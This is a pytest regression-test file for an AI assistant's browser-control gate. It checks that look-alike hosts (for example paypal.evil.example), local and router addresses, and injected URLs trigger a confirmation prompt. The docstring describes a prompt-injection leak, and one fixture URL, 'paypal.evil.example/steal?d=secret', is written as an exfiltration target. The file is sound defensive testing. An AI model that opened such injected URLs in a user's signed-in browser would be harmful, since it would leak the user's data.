"""A site the user didn't name must ask before it opens, in either browser.

Regression: the gate used to be "the host's first label appears anywhere in
what the user said", so "open paypal" opened paypal.evil.example (and
"open that page" opened a.evil.example) in the user's own signed-in
browser, with no confirmation -- exactly the injected-URL leak the gate
exists to stop.
"""

from __future__ import annotations

import pytest

from ultron.core.utils import host_named_by_user
from ultron.server import browser_control, pc_control

LOOK_ALIKES = [
    # (host the model wants to open, what the user actually said)
    ("paypal.evil.example", "open paypal"),
    ("github.com.evil.example", "open github"),
    ("github.com.evil.example", "open github.com"),
    ("a.evil.example", "open that page"),
    ("in.evil.example", "open instagram"),
    ("mail.evil.example", "open my mailbox"),
    ("the.com", "open the page"),
    ("x.com", "open x"),
    ("github-login.example", "open github"),
    ("evilgithub.example", "open github"),
    # Internal / local targets always ask, however they were mentioned.
    ("127.0.0.1", "open room 127 please"),
    ("127.0.0.1", "open 127.0.0.1"),
    ("192.168.1.1", "open 192.168.1.1"),
    ("localhost", "open localhost"),
    ("router.local", "open router.local"),
    ("intranet", "open intranet"),
]

NAMED = [
    ("github.com", "open github"),
    ("www.github.com", "open github"),
    ("docs.github.com", "open the github docs"),
    ("github.com", "open github.com please"),
    ("bbc.co.uk", "open bbc"),
    ("www.bbc.co.uk", "open the bbc"),
    ("stackoverflow.com", "open stackoverflow"),
]


@pytest.mark.parametrize(("host", "said"), LOOK_ALIKES)
def test_look_alike_hosts_are_not_named(host, said):
    assert not host_named_by_user(host, said)


@pytest.mark.parametrize(("host", "said"), NAMED)
def test_named_sites_still_open_without_asking(host, said):
    assert host_named_by_user(host, said)


@pytest.fixture
def own_browser(monkeypatch):
    opened = []
    monkeypatch.setattr(pc_control.webbrowser, "open", opened.append)
    monkeypatch.setattr(pc_control, "_OPENED", {})
    monkeypatch.setattr(pc_control, "_switch_to_tab", lambda site: False)
    monkeypatch.setattr(pc_control, "_showing", lambda site: False)
    return opened


@pytest.mark.parametrize(
    ("url", "said"),
    [
        ("paypal.evil.example/steal?d=secret", "open paypal"),
        ("a.evil.example", "open that page"),
        ("127.0.0.1:8000/admin", "open room 127 please"),
        ("router.local/admin", "open router"),
    ],
)
def test_open_website_asks_before_a_look_alike(own_browser, url, said):
    result = pc_control.run("open_website", {"url_or_search": url}, said)
    assert isinstance(result, dict) and result["action"] == "open_url"
    # The confirmation shows the whole URL, query string included, so the
    # user can see where their yes would actually go.
    assert url in result["confirm"]
    assert own_browser == []


def test_open_website_opens_the_named_site(own_browser):
    result = pc_control.run(
        "open_website", {"url_or_search": "github.com"}, "open github"
    )
    assert result == "Opened github.com."
    assert own_browser == ["https://github.com"]


def test_browser_open_asks_before_a_look_alike(monkeypatch):
    went = []
    monkeypatch.setattr(
        browser_control, "execute", lambda action, args: went.append((action, args))
    )
    result = browser_control.run(
        "browser_open", {"url": "https://paypal.evil.example/steal"}, "open paypal"
    )
    assert isinstance(result, dict) and result["action"] == "browser_goto"
    assert "paypal.evil.example/steal" in result["confirm"]
    assert went == []


def test_browser_open_opens_the_named_site(monkeypatch):
    went = []
    monkeypatch.setattr(
        browser_control,
        "execute",
        lambda action, args: went.append((action, args)) or "opened",
    )
    result = browser_control.run(
        "browser_open", {"url": "https://github.com"}, "open github"
    )
    assert result == "opened"
    assert went == [("browser_goto", {"url": "https://github.com"})]
